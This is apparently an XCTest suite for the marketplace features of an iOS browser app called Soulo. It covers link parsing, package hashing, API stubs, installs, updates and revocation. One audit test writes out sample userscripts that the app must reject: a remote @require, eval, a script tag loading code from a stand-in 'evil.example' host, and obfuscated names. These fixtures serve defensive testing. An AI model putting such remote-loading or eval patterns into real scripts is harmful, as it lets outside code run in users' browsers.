import XCTest
@testable import Soulo

private let workID = "0b7d9f2e-3c41-4a58-9e6a-5f1d2c8b7a90"

final class CustomMarketRouteTests: XCTestCase {
    func testWorkLinkAndUniversalLinkParseAndNormalize() throws {
        for source in [
            "soulo://custom-market/work/\(workID)?version=2",
            "soulo://custom-market/work/\(workID)",
            "SOULO://Custom-Market/work/\(workID.uppercased())?version=1",
            "https://soulo.dkluge.com/custom-market/work/\(workID)",
            "https://soulo.dkluge.com/custom-market/work/\(workID.uppercased())?version=3"
        ] {
            XCTAssertEqual(SouloURLRoute.parse(try XCTUnwrap(URL(string: source))), .customMarket(workID: workID), source)
        }
    }

    func testMalformedWorkLinksAreNotTurnedIntoSearches() throws {
        for source in [
            "soulo://custom-market", "soulo://custom-market/", "soulo://custom-market/work",
            "soulo://custom-market/work/not-a-uuid",
            "soulo://custom-market/work/\(workID)/extra", "soulo://custom-market/other/\(workID)",
            "soulo://custom-market/work/\(workID)?version=2&x=1", "soulo://custom-market/work/\(workID)#frag",
            "soulo://user:pw@custom-market/work/\(workID)", "soulo://custom-market:80/work/\(workID)"
        ] {
            XCTAssertNil(SouloURLRoute.parse(try XCTUnwrap(URL(string: source))), source)
        }
        // Non-soulo host universal links remain plain web opens, not customMarket routes
        let otherHost = try XCTUnwrap(URL(string: "https://example.com/custom-market/work/\(workID)"))
        XCTAssertEqual(SouloURLRoute.parse(otherHost), .open(otherHost))
    }
}

final class CustomMarketConfigurationTests: XCTestCase {
    func testVersionComparisonIsNumericAndPadsMissingParts() {
        XCTAssertTrue(CustomMarketConfiguration.isVersion("1.2.23", atLeast: "1.2.23"))
        XCTAssertTrue(CustomMarketConfiguration.isVersion("1.10.0", atLeast: "1.2.23"))
        XCTAssertTrue(CustomMarketConfiguration.isVersion("2", atLeast: "1.9.9"))
        XCTAssertFalse(CustomMarketConfiguration.isVersion("1.2.9", atLeast: "1.2.23"))
        XCTAssertFalse(CustomMarketConfiguration.isVersion("1.2", atLeast: "1.2.1"))
    }

    func testDefaultServerIsProductionOverTLS() {
        XCTAssertEqual(CustomMarketConfiguration.production.absoluteString, "https://api2.dkluge.com/api")
        XCTAssertEqual(CustomMarketConfiguration.marketBase.path.hasSuffix("/soulo/custom-market/v1"), true)
    }

    func testSHA256HexMatchesTheKnownVector() {
        XCTAssertEqual(CustomMarketSession.sha256Hex("abc"), "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad")
    }

    func testCanonicalJSONMatchesBackendVector() throws {
        let pkg = MarketPackage(
            minSouloVersion: "1.2.23",
            platform: .init(name: "百科搜索", homeURL: "https://zh.wikipedia.org", url: "https://zh.wikipedia.org/w/index.php?search=%@")
        )
        let data = try JSONEncoder().encode(pkg)
        let val = try JSONDecoder().decode(MarketJSONValue.self, from: data)
        let expectedCanonical = #"{"minSouloVersion":"1.2.23","module":"platform","platform":{"homeURL":"https://zh.wikipedia.org","name":"百科搜索","url":"https://zh.wikipedia.org/w/index.php?search=%@"},"schema":"soulo.custom.v1"}"#
        XCTAssertEqual(val.canonicalJSONString(), expectedCanonical)
        XCTAssertEqual(try pkg.canonicalSHA256(), CustomMarketSession.sha256Hex(expectedCanonical))
    }

    func testCodeAuditRejectsObfuscationAndRemoteLoading() {
        XCTAssertNoThrow(try CustomMarketCodeAudit.auditUserScript(CustomizationExamples.source(for: .script)))
        for bad in [
            "// ==UserScript==\n// @name x\n// @match https://example.com/*\n// @require https://cdn.example.com/a.js\n// ==/UserScript==\nconsole.log(1);",
            "// ==UserScript==\n// @name x\n// @match https://example.com/*\n// ==/UserScript==\neval('alert(1)');",
            "// ==UserScript==\n// @name x\n// @match https://example.com/*\n// ==/UserScript==\nconst s=document.createElement('script');s.src='https://evil.example/a.js';",
            "// ==UserScript==\n// @name x\n// @match https://example.com/*\n// ==/UserScript==\nconst _0x1234=1,_0x5678=2,_0x9abc=3;"
        ] {
            XCTAssertThrowsError(try CustomMarketCodeAudit.auditUserScript(bad), bad)
        }
    }

    func testBuiltInAppIconsHaveBundledStylesWithPreviewImages() {
        XCTAssertEqual(SouloAppIconStyle.selectableStyles, [.soulo, .dark, .ink, .aurora, .ember, .portrait, .reading, .cat])
        XCTAssertNil(SouloAppIconStyle.soulo.systemName)
        for style in SouloAppIconStyle.selectableStyles {
            XCTAssertNotNil(UIImage(named: style.previewAssetName), "Missing preview asset for \(style.rawValue)")
        }
    }
}

/// Serves canned responses so client and session logic runs without a network.
final class MarketStubProtocol: URLProtocol {
    nonisolated(unsafe) static var handler: ((URLRequest) -> (Int, Data))?
    nonisolated(unsafe) static var requests: [URLRequest] = []
    override class func canInit(with request: URLRequest) -> Bool { true }
    override class func canonicalRequest(for request: URLRequest) -> URLRequest { request }
    override func startLoading() {
        var request = self.request
        if request.httpBody == nil, let stream = request.httpBodyStream {
            stream.open(); defer { stream.close() }
            var data = Data(); var buffer = [UInt8](repeating: 0, count: 4096)
            while stream.hasBytesAvailable { let n = stream.read(&buffer, maxLength: buffer.count); if n <= 0 { break }; data.append(buffer, count: n) }
            request.httpBody = data
        }
        Self.requests.append(request)
        guard let handler = Self.handler else { client?.urlProtocol(self, didFailWithError: URLError(.notConnectedToInternet)); return }
        let (status, data) = handler(request)
        if status < 0 { client?.urlProtocol(self, didFailWithError: URLError(.notConnectedToInternet)); return }
        client?.urlProtocol(self, didReceive: HTTPURLResponse(url: request.url!, statusCode: status, httpVersion: nil, headerFields: nil)!, cacheStoragePolicy: .notAllowed)
        client?.urlProtocol(self, didLoad: data)
        client?.urlProtocolDidFinishLoading(self)
    }
    override func stopLoading() {}
    static func reset() { handler = nil; requests = [] }
    static func session() -> URLSession {
        let configuration = URLSessionConfiguration.ephemeral
        configuration.protocolClasses = [MarketStubProtocol.self]
        return URLSession(configuration: configuration)
    }
}

private final class FixedAuthorizer: CustomMarketAuthorizing, @unchecked Sendable {
    var token: String?
    var renewed: String?
    private(set) var refreshes = 0
    init(token: String?, renewed: String? = nil) { self.token = token; self.renewed = renewed }
    func accessToken() async -> String? { token }
    func refreshAfterUnauthorized() async -> String? { refreshes += 1; token = renewed; return renewed }
}

final class CustomMarketClientTests: XCTestCase {
    private let base = URL(string: "http://127.0.0.1:8811/api/soulo/custom-market/v1")!
    override func setUp() { MarketStubProtocol.reset() }
    override func tearDown() { MarketStubProtocol.reset() }

    private func client(_ authorizer: FixedAuthorizer? = nil) -> CustomMarketClient {
        CustomMarketClient(baseURL: base, session: MarketStubProtocol.session(), authorizer: authorizer)
    }
    private func json(_ value: Any) -> Data { try! JSONSerialization.data(withJSONObject: value) }
    private let workJSON: [String: Any] = [
        "id": workID, "module": "platform", "name": "百科搜索", "summary": "维基百科", "authorName": "Ada",
        "version": 2, "minSouloVersion": "1.2.23", "host": "zh.wikipedia.org",
        "hasScript": false, "permissions": [], "sites": ["zh.wikipedia.org"], "contentRating": "everyone",
        "publishedAt": "2026-11-27T06:00:00.000Z",
        "installUrl": "soulo://custom-market/work/\(workID)?version=2"
    ]

    func testListSendsFiltersAndDecodesTheContractShape() async throws {
        MarketStubProtocol.handler = { [self] _ in (200, json(["items": [workJSON], "nextCursor": "abc", "visibleModules": ["home", "platform"]])) }
        let page = try await client().works(module: .platform, sort: "newest", query: " 百科 ", cursor: "c1", limit: 30)
        XCTAssertEqual(page.items.first?.id, workID)
        XCTAssertEqual(page.items.first?.host, "zh.wikipedia.org")
        XCTAssertEqual(page.nextCursor, "abc")
        XCTAssertEqual(page.visibleModules, [.home, .platform])
        let request = try XCTUnwrap(MarketStubProtocol.requests.first)
        let items = URLComponents(url: try XCTUnwrap(request.url), resolvingAgainstBaseURL: false)?.queryItems ?? []
        XCTAssertEqual(items.first { $0.name == "q" }?.value, "百科")
        XCTAssertEqual(items.first { $0.name == "cursor" }?.value, "c1")
        XCTAssertEqual(items.first { $0.name == "module" }?.value, "platform")
        XCTAssertEqual(items.first { $0.name == "sort" }?.value, "newest")
        XCTAssertNil(request.value(forHTTPHeaderField: "Authorization"))
    }

    func testDetailDecodesPackageAndRevokedStatus() async throws {
        var detail = workJSON
        detail["package"] = ["schema": "soulo.custom.v1", "module": "platform", "minSouloVersion": "1.2.23",
                             "platform": ["name": "百科搜索", "homeURL": "https://zh.wikipedia.org", "url": "https://zh.wikipedia.org/w/index.php?search=%@"]]
        MarketStubProtocol.handler = { [self] _ in (200, json(detail)) }
        let work = try await client().work(id: workID)
        XCTAssertEqual(work.package.platform?.url, "https://zh.wikipedia.org/w/index.php?search=%@")
        XCTAssertEqual(work.version, 2)

        MarketStubProtocol.handler = { [self] _ in (410, json(["error": ["code": "VERSION_REVOKED", "message": "Unsafe code"]])) }
        do { _ = try await client().work(id: workID); XCTFail() } catch let error as CustomMarketError {
            XCTAssertTrue(error.isRevoked)
            XCTAssertEqual(error, .revoked(reason: "Unsafe code"))
        }
    }

    func testGovernanceEndpointsWork() async throws {
        MarketStubProtocol.handler = { [self] _ in (200, json(["visibleModules": ["home", "platform"], "toggles": ["script": false, "webExtension": false]])) }
        let cfg = try await client().config()
        XCTAssertFalse(cfg.toggles.script)
        XCTAssertFalse(cfg.toggles.webExtension)

        MarketStubProtocol.handler = { [self] _ in (201, json(["id": 42, "status": "open"])) }
        let rep = try await client().report(workID: workID, request: .init(version: 1, category: .broken, detail: "Broken link"))
        XCTAssertEqual(rep.id, 42)

        MarketStubProtocol.handler = { [self] _ in (200, json(["items": [["workId": workID, "version": 1, "status": "revoked", "revoked": true, "revokedReason": "Bad", "latestPublishedVersion": NSNull()]]])) }
        let statuses = try await client().checkStatuses([.init(workId: workID, version: 1)])
        XCTAssertEqual(statuses.first?.revoked, true)
    }

    func testAnExpiredTokenIsRefreshedOnceAndTheRequestRetried() async throws {
        var calls = 0
        MarketStubProtocol.handler = { [self] request in
            calls += 1
            return request.value(forHTTPHeaderField: "Authorization") == "Bearer old"
                ? (401, json(["error": ["code": "UNAUTHENTICATED", "message": "x"]])) : (200, json(["items": []]))
        }
        let authorizer = FixedAuthorizer(token: "old", renewed: "new")
        let result = try await client(authorizer).mySubmissions()
        XCTAssertEqual(result, [])
        XCTAssertEqual(calls, 2); XCTAssertEqual(authorizer.refreshes, 1)
    }

    func testSignedOutAccountEndpointsNeverReachTheNetwork() async {
        MarketStubProtocol.handler = { _ in (200, Data()) }
        do { _ = try await client(FixedAuthorizer(token: nil)).mySubmissions(); XCTFail() } catch { XCTAssertEqual(error as? CustomMarketError, .unauthenticated) }
        XCTAssertTrue(MarketStubProtocol.requests.isEmpty)
    }
}

@MainActor
final class CustomMarketSessionTests: XCTestCase {
    private let base = URL(string: "http://127.0.0.1:8811/api")!
    override func setUp() { MarketStubProtocol.reset() }
    override func tearDown() { MarketStubProtocol.reset() }

    private func defaults() throws -> UserDefaults {
        let name = "CustomMarketSession." + UUID().uuidString
        let defaults = try XCTUnwrap(UserDefaults(suiteName: name))
        addTeardownBlock { defaults.removePersistentDomain(forName: name) }
        return defaults
    }
    private func session(_ store: any CustomMarketCredentialStore = MemoryCredentialStore(), _ defaults: UserDefaults) -> CustomMarketSession {
        CustomMarketSession(store: store, session: MarketStubProtocol.session(), baseURL: base, defaults: defaults)
    }
    private func reply(_ value: [String: Any]) -> (Int, Data) { (201, try! JSONSerialization.data(withJSONObject: value)) }

    func testSignInPostsTheProofAndKeepsTheSession() async throws {
        let store = MemoryCredentialStore(), defaults = try defaults()
        MarketStubProtocol.handler = { [self] _ in reply(["code": 0, "data": ["token": "access", "refresh_token": "refresh", "expires_in": 259200, "isNewUser": true, "user": ["nickname": "ada"]]]) }
        let account = session(store, defaults)
        try await account.signIn(with: .init(identityToken: "apple.jwt.value", rawNonce: "raw-nonce", fullName: nil))
        XCTAssertTrue(account.isSignedIn)
        XCTAssertEqual(account.displayName, "ada")
        XCTAssertEqual(store.load()?.refreshToken, "refresh")
    }
}

@MainActor
final class CustomMarketInstallerTests: XCTestCase {
    private var savedPlatforms: [SearchPlatform] = []
    private var savedGroups: [CustomGroup] = []
    private var tempDir: URL!
    private var library: CustomizationLibrary!
    private var records: CustomMarketInstallStore!
    private var installer: CustomMarketInstaller!

    override func setUp() async throws {
        let store = PlatformDataStore.shared
        savedPlatforms = store.platforms; savedGroups = store.customGroups
        tempDir = FileManager.default.temporaryDirectory.appendingPathComponent("MarketInstallerTests." + UUID().uuidString)
        library = CustomizationLibrary(root: tempDir)
        let name = "CustomMarketInstaller." + UUID().uuidString
        let defaults = try XCTUnwrap(UserDefaults(suiteName: name))
        addTeardownBlock {
            defaults.removePersistentDomain(forName: name)
            try? FileManager.default.removeItem(at: self.tempDir)
        }
        records = CustomMarketInstallStore(defaults: defaults)
        installer = CustomMarketInstaller(platforms: store, library: library, records: records)
    }

    override func tearDown() async throws {
        let store = PlatformDataStore.shared
        store.platforms = savedPlatforms; store.customGroups = savedGroups
        store.savePlatforms(); store.saveGroups()
        MarketStubProtocol.reset()
    }

    private func platformWork(version: Int = 1, name: String = "百科搜索", url: String = "https://example.org/wiki-test/search?q=%@", sha: String? = nil) -> MarketWorkDetail {
        let pkg = MarketPackage(minSouloVersion: "1.2.23", platform: .init(name: name, homeURL: "https://example.org", url: url))
        return MarketWorkDetail(id: workID, module: .platform, name: name, summary: "", authorName: "Ada",
            version: version, minSouloVersion: "1.2.23", host: "example.org",
            packageSha256: sha ?? (try? pkg.canonicalSHA256()), package: pkg)
    }

    private func copies(of url: String) -> [SearchPlatform] { PlatformDataStore.shared.platforms.filter { $0.searchURLTemplate == url } }

    func testOnlyExistingMarketExtensionsUpdateWithoutASecondInstallReview() async throws {
        guard #available(iOS 18.4, *) else { throw XCTSkip("Native extensions") }
        let service = BrowserExtensionService(extensionRoot: tempDir.appendingPathComponent("extensions"))
        installer.extensions = service
        func work(_ version: Int) throws -> MarketWorkDetail {
            let package = MarketPackage(minSouloVersion: "1.2.23", webExtension: .init(manifest: [
                "name": .string("Market test"), "manifest_version": .integer(3), "version": .string("\(version).0"),
                "description": .string("Market update fixture"), "permissions": .array([.string("tabs")])
            ], files: [:]))
            return MarketWorkDetail(id: workID, module: .webExtension, name: "Market test", summary: "", authorName: "QA",
                version: version, minSouloVersion: "1.2.23", host: "", packageSha256: try package.canonicalSHA256(), package: package)
        }
        let first = try work(1)
        let outcome = try await installer.installAsync(first, into: .region(.international))
        XCTAssertEqual(outcome, .requiresExtensionReview)
        let preview = try await installer.prepareExtensionPreview(for: first)
        var access = preview.access
        access.setPermission("tabs", allowed: false)
        let record = try await service.installWebExtension(preview, access: access)
        defer { service.deleteWebExtension(record.id) }
        installer.recordExtensionInstalled(first, record: record)
        service.setWebExtensionEnabled(record.id, enabled: false)
        let update = try await installer.installAsync(work(2), into: .region(.international))
        XCTAssertEqual(update, .updated)
        XCTAssertEqual(service.webExtensions.map(\.id), [record.id])
        XCTAssertEqual(service.webExtensions.first?.version, "2.0")
        XCTAssertEqual(service.webExtensions.first?.isEnabled, false)
        XCTAssertFalse(service.webExtensionAccess(record.id).allowsPermission("tabs"))
        XCTAssertEqual(records[workID]?.version, 2)
    }

    func testMarketAutoUpdateReusesPublishedStatusAndNeverInstallsUnknownWorks() async throws {
        guard BrowserResourcePolicy.shared.allowsSpeculation else { throw XCTSkip("Updates paused") }
        let suite = UUID().uuidString
        let defaults = try XCTUnwrap(UserDefaults(suiteName: suite))
        defer { defaults.removePersistentDomain(forName: suite) }
        let service = BrowserExtensionService(extensionRoot: tempDir.appendingPathComponent("scripts"), updateDefaults: defaults)
        installer.extensions = service
        func package(_ version: Int) -> MarketPackage {
            MarketPackage(minSouloVersion: "1.2.23", scriptSource: """
            // ==UserScript==
            // @name Market fixture
            // @version \(version).0
            // @match https://example.org/*
            // @grant none
            // ==/UserScript==
            window.installed = \(version);
            """)
        }
        let first = package(1), next = package(2)
        let initial = MarketWorkDetail(id: workID, module: .script, name: "Fixture", summary: "", authorName: "QA",
            version: 1, minSouloVersion: "1.2.23", host: "", packageSha256: try first.canonicalSHA256(), package: first)
        _ = try await installer.installAsync(initial, into: .region(.international))
        let id = try XCTUnwrap(records[workID]?.scriptID)
        let status = try JSONSerialization.data(withJSONObject: ["items": [
            ["workId": workID, "version": 1, "status": "approved", "revoked": false, "latestPublishedVersion": 2],
            ["workId": "unknown", "version": 1, "status": "approved", "revoked": false, "latestPublishedVersion": 5]
        ]])
        let detail = try JSONSerialization.data(withJSONObject: ["id": workID, "version": 2, "name": "Fixture",
            "authorName": "QA", "minSouloVersion": "1.2.23", "packageSha256": try next.canonicalSHA256(),
            "package": try JSONSerialization.jsonObject(with: JSONEncoder().encode(next))])
        let api = CustomMarketClient(baseURL: URL(string: "https://example.org/api")!, session: MarketStubProtocol.session())
        MarketStubProtocol.reset()
        MarketStubProtocol.handler = { (200, $0.url?.lastPathComponent == "status" ? status : detail) }
        _ = try await installer.refreshInstalled(using: api)
        defaults.set(false, forKey: WebExtensionStoreInstallService.automaticUpdatesKey)
        await installer.updateInstalledAddOns(using: api, defaults: defaults)
        XCTAssertEqual(MarketStubProtocol.requests.count, 1)
        defaults.set(true, forKey: WebExtensionStoreInstallService.automaticUpdatesKey)
        let now = Date()
        MarketStubProtocol.handler = { _ in (503, Data()) }
        await installer.updateInstalledAddOns(using: api, defaults: defaults, now: now)
        XCTAssertEqual(service.userScript(id: id)?.version, "1.0")
        MarketStubProtocol.handler = { _ in (200, detail) }
        await installer.updateInstalledAddOns(using: api, defaults: defaults, now: now.addingTimeInterval(10))
        XCTAssertEqual(MarketStubProtocol.requests.count, 2)
        await installer.updateInstalledAddOns(using: api, defaults: defaults, now: now.addingTimeInterval(3_600))
        await installer.updateInstalledAddOns(using: api, defaults: defaults, now: now.addingTimeInterval(7_200))
        XCTAssertEqual(service.userScript(id: id)?.version, "2.0")
        XCTAssertEqual(records[workID]?.version, 2)
        XCTAssertEqual(MarketStubProtocol.requests.count, 3)
    }

    func testInstallPlatformAndVerifyIntegrityMismatchIsBlocked() throws {
        let uniqueURL = "https://example.org/search-\(UUID().uuidString.prefix(8))?q=%@"
        let tampered = platformWork(url: uniqueURL, sha: String(repeating: "0", count: 64))
        XCTAssertThrowsError(try installer.install(tampered, into: .region(.international))) { error in
            XCTAssertEqual(error as? CustomMarketError, .integrityMismatch)
        }

        let item = platformWork(url: uniqueURL)
        XCTAssertEqual(try installer.install(item, into: .region(.international)), .installed)
        let installed = try XCTUnwrap(copies(of: uniqueURL).first)
        XCTAssertEqual(installed.name, "百科搜索")
        XCTAssertEqual(installer.state(for: item), .installed(version: 1))

        // Updating to v2 keeps the platform identity and skips automatic backups.
        let v2URL = "https://example.org/search-\(UUID().uuidString.prefix(8))-v2?q=%@"
        let v2 = platformWork(version: 2, name: "百科搜索 v2", url: v2URL)
        XCTAssertEqual(installer.state(for: v2), .updateAvailable(installed: 1))
        XCTAssertEqual(try installer.install(v2, into: .region(.international)), .updated)
        XCTAssertTrue(records.platformBackups.isEmpty)
        XCTAssertEqual(copies(of: v2URL).first?.id, installed.id)
        XCTAssertEqual(installer.state(for: v2), .installed(version: 2))

        let updated = try XCTUnwrap(copies(of: v2URL).first)
        installer.platforms.toggleVisibility(platform: updated)
        XCTAssertFalse(installer.appliedWorkIDs(for: .platform).contains(workID))
        try installer.applyInstalledWork(v2, into: .region(.international))
        XCTAssertEqual(copies(of: v2URL).map(\.id), [installed.id])
        XCTAssertTrue(installer.appliedWorkIDs(for: .platform).contains(workID))
    }

    func testInstallingHomePreservesManualCopiesAndRevocationRestoresDefault() async throws {
        // Apply an initial local home page first
        let originalHTML = "<!doctype html><html><body><h1>My Original Home</h1></body></html>"
        try library.apply(try CustomizationLanding.parse(originalHTML, module: .home), for: .home)
        let manualHTML = "<h1>Manually saved</h1>"
        try library.saveCopy(Data(manualHTML.utf8), name: "Manual", for: .home)

        // Installing a market page leaves the existing saved copies untouched.
        let marketHTML = "<!doctype html><html><body><h1>Market Home</h1></body></html>"
        let pkg = MarketPackage(module: .home, minSouloVersion: "1.2.23", html: marketHTML)
        let work = MarketWorkDetail(id: workID, module: .home, name: "Market Home", summary: "", authorName: "Ada",
            version: 1, minSouloVersion: "1.2.23", host: "", packageSha256: try pkg.canonicalSHA256(), package: pkg)
        let outcome = try await installer.installAsync(work, into: .region(.international))
        XCTAssertEqual(outcome, .installed)
        XCTAssertEqual(library.layouts[.home]?.html?.source, marketHTML)
        XCTAssertEqual(library.savedCopies.count, 1)
        XCTAssertEqual(try String(data: library.content(for: library.savedCopies[0]), encoding: .utf8), manualHTML)

        // Now simulate server revoking v1 -> syncRevocations restores default home & marks record revoked!
        MarketStubProtocol.handler = { _ in
            let payload: [String: Any] = ["items": [["workId": workID, "version": 1, "status": "revoked", "revoked": true, "revokedReason": "Policy violation", "latestPublishedVersion": NSNull()]]]
            return (200, try! JSONSerialization.data(withJSONObject: payload))
        }
        let client = CustomMarketClient(baseURL: URL(string: "http://127.0.0.1:8811/api/soulo/custom-market/v1")!, session: MarketStubProtocol.session())
        let disabled = await installer.syncRevocations(using: client)
        XCTAssertEqual(disabled, ["Market Home"])
        XCTAssertNil(library.layouts[.home], "Revoked market home must be disabled")
        XCTAssertEqual(installer.state(for: work), .revoked(version: 1, reason: "Policy violation"))
    }

    func testRevokingHomeRestoresDefaultEvenWhenExistingDraftCannotBeRead() throws {
        let html = "<!doctype html><html><body><h1>Market home</h1></body></html>"
        let package = MarketPackage(module: .home, minSouloVersion: "1.2.23", html: html)
        let work = MarketWorkDetail(id: workID, module: .home, name: "Market home", summary: "", authorName: "Ada",
            version: 1, minSouloVersion: "1.2.23", host: "", packageSha256: try package.canonicalSHA256(), package: package)
        try installer.install(work, into: .region(.international))
        try library.saveDraft(Data("<h1>Draft</h1>".utf8), for: .home)
        let draftURL = tempDir.appendingPathComponent(CustomizationModule.home.rawValue + ".draft")
        let oversizedDraft = Data(repeating: 65, count: CustomizationModule.home.byteLimit + 1)
        try oversizedDraft.write(to: draftURL)
        XCTAssertNil(library.draft(for: .home))

        installer.applyRevocation(workID: workID, version: 1, reason: "Withdrawn")

        XCTAssertNil(library.layouts[.home])
        XCTAssertNil(CustomizationLibrary(root: tempDir).layouts[.home])
        XCTAssertEqual(try Data(contentsOf: draftURL), oversizedDraft)
        let saved = try XCTUnwrap(library.savedCopies.first)
        XCTAssertEqual(try library.content(for: saved), Data(html.utf8))
        XCTAssertEqual(installer.state(for: work), .revoked(version: 1, reason: "Withdrawn"))
    }

    func testRemovingActiveMarketHomeKeepsTheUsersDraftAndCopies() async throws {
        let html = "<h1>Installed home</h1>"
        let package = MarketPackage(module: .home, minSouloVersion: "1.2.23", html: html)
        let work = MarketWorkDetail(id: workID, module: .home, name: "Installed home", summary: "", authorName: "Ada",
            version: 1, minSouloVersion: "1.2.23", host: "", packageSha256: try package.canonicalSHA256(), package: package)
        _ = try await installer.installAsync(work, into: .region(.international))
        let draft = Data("<h1>Local draft</h1>".utf8)
        try library.saveDraft(draft, for: .home)
        try library.saveCopy(Data("<h1>Saved copy</h1>".utf8), name: "My home", for: .home)
        try installer.removeInstalledWork(workID: workID)
        XCTAssertNil(library.activeSource(for: .home))
        XCTAssertNil(records[workID])
        XCTAssertEqual(library.draft(for: .home), draft)
        XCTAssertEqual(library.savedCopies.map(\.name), ["My home"])
    }

    func testOrbitLayoutSurvivesOnlyAnInPlaceUpdateOfTheOfficialWork() throws {
        let orbitID = "888e8d93-0f83-4bb8-8b7a-6e901a481ec0"
        func install(_ version: Int, id: String) throws -> CustomizationHTML {
            let source = "<h1>Orbit</h1><!-- \(version) -->"
            let package = MarketPackage(module: .home, minSouloVersion: "1.2.37", html: source)
            let detail = MarketWorkDetail(id: id, module: .home, name: "星屿桌面", summary: "", authorName: "QA",
                version: version, minSouloVersion: "1.2.37", host: "",
                packageSha256: try package.canonicalSHA256(), package: package)
            try installer.install(detail, into: .region(.international))
            return try XCTUnwrap(library.layouts[.home]?.html)
        }
        let prior = try install(4, id: orbitID)
        let state = #"{"note":"Local","order":{"0":["date","l0"]}}"#
        try library.saveTemplateState(state, for: prior, module: .home)
        let next = try install(5, id: orbitID)
        XCTAssertEqual(library.templateState(for: next, module: .home), state)
        let other = try install(6, id: workID)
        XCTAssertNil(library.templateState(for: other, module: .home))
        try library.saveTemplateState(state, for: other, module: .home)
        let switched = try install(7, id: orbitID)
        XCTAssertNil(library.templateState(for: switched, module: .home))
    }

    func testHomeUpdateCarriesTemplateLinksOnlyWithinTheActiveWork() throws {
        let scope = SearchGroupScope.region(.international)
        func install(_ version: Int, id: String = workID) throws -> CustomizationHTML {
            let source = CustomizationExamples.source(for: .home) + "<!-- \(version) -->"
            let package = MarketPackage(module: .home, minSouloVersion: "1.2.23", html: source)
            let detail = MarketWorkDetail(id: id, module: .home, name: "Soulo", summary: "", authorName: "QA",
                version: version, minSouloVersion: "1.2.23", host: "",
                packageSha256: try package.canonicalSHA256(), package: package)
            try installer.install(detail, into: scope)
            return try XCTUnwrap(library.layouts[.home]?.html)
        }
        let original = try install(4)
        let state = #"{"custom":[{"id":"1","title":"Saved","url":"https://example.org/"}],"order":["1"]}"#
        try library.saveTemplateState(state, for: original, module: .home)
        let updated = try install(5)
        XCTAssertEqual(library.templateState(for: updated, module: .home), state)
        XCTAssertEqual(library.templateState(for: original, module: .home), state)
        let other = try install(6, id: UUID().uuidString.lowercased())
        XCTAssertNil(library.templateState(for: other, module: .home))
        try library.saveTemplateState("{}", for: other, module: .home)
        let switched = try install(7)
        XCTAssertNil(library.templateState(for: switched, module: .home))
        try library.saveTemplateState("{}", for: switched, module: .home)
        let target = try CustomizationHTML.parse(CustomizationExamples.source(for: .home) + "<!-- 8 -->")
        try library.saveTemplateState(state, for: target, module: .home)
        let restored = try install(8)
        XCTAssertEqual(library.templateState(for: restored, module: .home), state)
    }

    func testHomeUpdateKeepsDraftAndRevocationKeepsLaterLocalPage() async throws {
        func work(_ version: Int) throws -> MarketWorkDetail {
            let package = MarketPackage(module: .home, minSouloVersion: "1.2.23",
                                        html: "<h1>Market \(version)</h1>")
            return MarketWorkDetail(id: workID, module: .home, name: "Market Home", summary: "", authorName: "Ada",
                version: version, minSouloVersion: "1.2.23", host: "",
                packageSha256: try package.canonicalSHA256(), package: package)
        }
        let first = try work(1)
        let second = try work(2)
        _ = try await installer.installAsync(first, into: .region(.international))
        try library.saveDraft(Data("<h1>Local draft</h1>".utf8), for: .home)
        XCTAssertEqual(installer.state(for: second), .updateAvailable(installed: 1))
        let outcome = try await installer.installAsync(second, into: .region(.international))
        XCTAssertEqual(outcome, .updated)
        XCTAssertEqual(library.draft(for: .home), Data("<h1>Local draft</h1>".utf8))
        let local = "<h1>Local home</h1>"
        try library.apply(CustomizationLanding.parse(local, module: .home), for: .home)
        XCTAssertEqual(installer.state(for: second), .notInstalled)
        installer.applyRevocation(workID: workID, version: second.version, reason: "Revoked")
        XCTAssertEqual(library.activeSource(for: .home), local)
        XCTAssertEqual(installer.state(for: try work(3)), .updateAvailable(installed: 2))
    }

    func testApplyingAnInstalledHomeUsesTheNewVersionAndUpdatesAppliedStatus() throws {
        func work(id: String, version: Int, html: String) throws -> MarketWorkDetail {
            let package = MarketPackage(module: .home, minSouloVersion: "1.2.23", html: html)
            return MarketWorkDetail(id: id, module: .home, name: "Market Home", summary: "", authorName: "Ada",
                version: version, minSouloVersion: "1.2.23", host: "",
                packageSha256: try package.canonicalSHA256(), package: package)
        }
        let scope = SearchGroupScope.region(.international)
        let first = try work(id: workID, version: 1, html: "<h1>First home</h1>")
        let second = try work(id: UUID().uuidString.lowercased(), version: 1, html: "<h1>Second home</h1>")
        try installer.install(first, into: scope)
        try installer.install(second, into: scope)
        XCTAssertEqual(installer.appliedWorkIDs(for: .home), [second.id])
        let originalDate = try XCTUnwrap(records[first.id]?.installedAt)

        let updatedHTML = "<h1>Updated first home</h1>"
        let updated = try work(id: first.id, version: 2, html: updatedHTML)
        let draft = Data("<h1>Saved draft</h1>".utf8)
        try library.saveDraft(draft, for: .home)
        try installer.applyInstalledWork(updated, into: scope)
        XCTAssertEqual(library.activeSource(for: .home), updatedHTML)
        XCTAssertEqual(library.draft(for: .home), draft)
        XCTAssertEqual(installer.appliedWorkIDs(for: .home), [first.id])
        XCTAssertEqual(records[first.id]?.version, 2)
        XCTAssertEqual(records[first.id]?.firstInstalledAt, originalDate)
        XCTAssertThrowsError(try installer.applyInstalledWork(first, into: scope))

        installer.applyRevocation(workID: second.id, reason: "Revoked")
        XCTAssertThrowsError(try installer.applyInstalledWork(second, into: scope))
        XCTAssertEqual(library.activeSource(for: .home), updatedHTML)
    }
}
